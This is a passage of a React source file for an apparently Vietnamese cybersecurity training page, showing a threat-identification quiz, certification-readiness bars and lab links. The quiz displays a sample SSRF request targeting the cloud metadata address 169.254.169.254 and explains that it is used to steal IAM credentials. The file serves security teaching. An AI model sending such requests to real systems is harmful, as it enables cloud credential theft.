                <code>{currentCaseStudy.logSnippet}</code>
              </div>
            </div>
          </section>
        </div>

        {/* ====================================================================
            RIGHT SIDEBAR: DAILY THREAT DRILL & CERTIFICATION ALIGNMENT (4 COLS)
           ==================================================================== */}
        <aside className="max-lg:[content-visibility:auto] max-lg:[contain-intrinsic-block-size:auto_65rem] lg:col-span-4 space-y-6">
          {/* §04: INTERACTIVE DAILY THREAT DRILL */}
          <div className="p-5 rounded-xl bg-t-surface border border-t-border shadow-xs space-y-3.5">
            <div className="flex items-center justify-between gap-2">
              <span className="font-mono-tech text-[10px] font-semibold px-2 py-0.5 rounded bg-t-accent-bg text-t-accent border border-t-accent/25 uppercase tracking-wider">
                §04 // DAILY THREAT DRILL
              </span>
              <span className="text-[11px] font-mono-tech text-t-warn font-semibold">
                +150 XP
              </span>
            </div>

            <h3 className="font-serif-editorial text-lg font-medium text-t-text leading-snug">
              Phân Tích Vector Tấn Công Trong HTTP Request
            </h3>

            <p className="text-xs text-t-text-3 leading-relaxed font-sans">
              Cụm Reverse Proxy WAF ghi nhận yêu cầu bất thường hướng về endpoint nội bộ dưới đây:
            </p>

            {/* Telemetry Snippet */}
            <div className="rounded-lg bg-t-terminal-bg p-3 font-mono-tech text-[11px] text-t-terminal-text overflow-x-auto space-y-1 border border-t-border">
              <div className="text-t-accent font-semibold">
                GET /api/v1/proxy?target=http://169.254.169.254/latest/meta-data/ HTTP/1.1
              </div>
              <div className="text-t-text-3">Host: app.enterprise-corp.internal</div>
              <div className="text-t-text-3">User-Agent: curl/7.88.1</div>
              <div className="text-t-text-3">Authorization: Bearer test_token</div>
            </div>

            {/* Interactive Options */}
            <div className="space-y-2">
              {[
                { label: "Server-Side Request Forgery (SSRF) nhắm vào AWS Metadata", isCorrect: true },
                { label: "Blind Time-Based SQL Injection qua tham số Target", isCorrect: false },
                { label: "Cross-Site Scripting (XSS) qua DOM Sink Injection", isCorrect: false },
                { label: "Broken Object Level Authorization (BOLA / IDOR)", isCorrect: false },
              ].map((opt, idx) => {
                const isSelected = drillAnswer === idx
                return (
                  <button
                    key={idx}
                    type="button"
                    disabled={drillSubmitted}
                    onClick={() => handleDrillSubmit(idx)}
                    className={`w-full text-left p-2.5 rounded-lg text-xs transition-colors flex items-start gap-2.5 cursor-pointer border ${
                      drillSubmitted
                        ? opt.isCorrect
                          ? "bg-t-ok-bg border-t-ok text-t-ok font-semibold"
                          : isSelected
                          ? "bg-t-crit-bg border-t-crit text-t-crit"
                          : "bg-t-surface-2 dark:bg-t-surface-2/50 border-t-border text-t-text-3 opacity-60"
                        : "bg-t-bg hover:bg-t-hover border-t-border text-t-text"
                    }`}
                  >
                    <span className="font-mono-tech text-[10px] font-bold px-1.5 py-0.5 rounded bg-t-surface border border-t-border text-t-text-3 shrink-0">
                      {String.fromCharCode(65 + idx)}
                    </span>
                    <span className="flex-1 leading-snug">{opt.label}</span>
                  </button>
                )
              })}
            </div>

            {drillSubmitted && (
              <div className="mt-2 p-3.5 rounded-lg bg-t-bg border border-t-border text-xs space-y-2">
                <div className="flex items-center gap-1.5 font-semibold font-mono-tech">
                  {drillAnswer === 0 ? (
                    <>
                      <Check className="h-4 w-4 text-t-ok shrink-0" />
                      <span className="text-t-ok">
                        Chính xác! +150 XP đã ghi nhận
                      </span>
                    </>
                  ) : (
                    <>
                      <AlertTriangle className="h-4 w-4 text-t-warn shrink-0" />
                      <span className="text-t-warn">
                        Phân tích bổ sung
                      </span>
                    </>
                  )}
                </div>
                <p className="text-t-text-3 text-[11px] leading-relaxed">
                  Địa chỉ IP{" "}
                  <code className="font-mono-tech text-t-accent bg-t-surface px-1 py-0.5 rounded border border-t-border">
                    169.254.169.254
                  </code>{" "}
                  thuộc dải link-local (RFC 3927) của AWS/Azure Instance Metadata Service (IMDS). Kẻ tấn công lợi dụng SSRF để đánh cắp phiên IAM tạm thời.
                </p>
                <button
                  type="button"
                  onClick={handleDrillReset}
                  className="inline-flex items-center gap-1 text-[11px] font-semibold text-t-accent hover:underline pt-1 cursor-pointer font-mono-tech"
                >
                  <RotateCcw className="h-3 w-3" />
                  <span>Làm lại bài tập</span>
                </button>
              </div>
            )}
          </div>

          {/* §05: INDUSTRY CERTIFICATION ROADMAP MAPPING */}
          <div className="p-5 rounded-xl bg-t-surface border border-t-border shadow-xs space-y-4">
            <div className="space-y-1">
              <span className="text-[10px] font-mono-tech font-semibold uppercase tracking-wider text-t-text-3 block">
                §05 // ĐỐI CHIẾU CHUẨN NGHỀ NGHIỆP
              </span>
              <div className="flex items-center gap-2">
                <Award className="h-4 w-4 text-t-accent" />
                <h3 className="font-serif-editorial text-base font-medium text-t-text">
                  Mức Độ Bao Phủ Chứng Chỉ Quốc Tế
                </h3>
              </div>
            </div>

            <p className="text-xs text-t-text-3 leading-relaxed font-sans">
              Nội dung bài học được ánh xạ trực tiếp theo khung kiến thức các chứng chỉ an ninh mạng uy tín:
            </p>

            <div className="space-y-3">
              {[
                { name: "CompTIA Security+ (SY0-701)", readiness: 85 },
                { name: "Certified Ethical Hacker (CEH v12)", readiness: 65 },
                { name: "OffSec Certified Professional (OSCP)", readiness: 45 },
                { name: "Certified Cloud Security (CCSP)", readiness: 35 },
              ].map((cert, i) => (
                <div key={i} className="space-y-1 min-w-0">
                  <div className="flex items-center justify-between gap-2 text-xs font-medium min-w-0">
                    <span className="text-t-text truncate min-w-0 flex-1" title={cert.name}>
                      {cert.name}
                    </span>
                    <span className="font-mono-tech text-t-accent font-semibold shrink-0">
                      {cert.readiness}%
                    </span>
                  </div>
                  <div className="h-1.5 w-full bg-t-surface-2 rounded-full overflow-hidden">
                    <div
                      className="h-full bg-t-accent rounded-full transition-all duration-300"
                      style={{ width: `${cert.readiness}%` }}
                    />
                  </div>
                </div>
              ))}
            </div>

            <div className="pt-1">
              <Link
                to="/learning-paths"
                className="w-full block text-center py-2.5 rounded-lg bg-t-surface-2 hover:bg-t-hover text-t-text font-mono-tech text-xs font-semibold transition-colors border border-t-border"
              >
                Khám Phá Lộ Trình Học Thuật →
              </Link>
            </div>
          </div>

          {/* §06: LABS & CERTIFICATE VERIFICATION PORTAL */}
          <div className="p-5 rounded-xl bg-t-surface-2 border border-t-border space-y-3">
            <div className="flex items-center gap-2 font-mono-tech text-xs text-t-accent font-semibold">
              <Terminal className="h-4 w-4" />
              <span>THAO TRƯỜNG LABS &amp; XÁC THỰC</span>
            </div>
            <p className="text-xs text-t-text-3 leading-relaxed font-sans">
              Thực hành khai thác trên môi trường cô lập và tra cứu tính toàn vẹn văn bằng Ed25519 / SHA-256 tại cổng xác thực công khai.
            </p>
            <div className="space-y-2 pt-1">
              <Link
                to="/labs"
                className="block w-full text-center py-2.5 rounded-lg bg-t-accent hover:bg-t-accent-hover text-white font-semibold text-xs transition-colors"
              >
                Mở Phòng Thí Nghiệm Thực Chiến
              </Link>
              <Link
                to="/verify"
                className="flex items-center justify-center gap-1.5 w-full py-2 rounded-lg bg-t-surface hover:bg-t-hover text-t-text font-mono-tech text-xs font-medium border border-t-border transition-colors"
              >
                <ShieldCheck className="h-3.5 w-3.5 text-t-accent" />
                <span>Cổng Tra Cứu Chứng Chỉ (/verify)</span>
              </Link>
            </div>
          </div>
        </aside>
      </div>

      {/* Lazy-Loaded Drawer */}
      <Suspense fallback={null}>
        {activeDrawerCourse && (
          <CourseSyllabusDrawer
            course={activeDrawerCourse}
            isOpen
            onClose={() => setDrawerCourse(null)}
          />
        )}
      </Suspense>
    </div>
  )
}

export default Learning
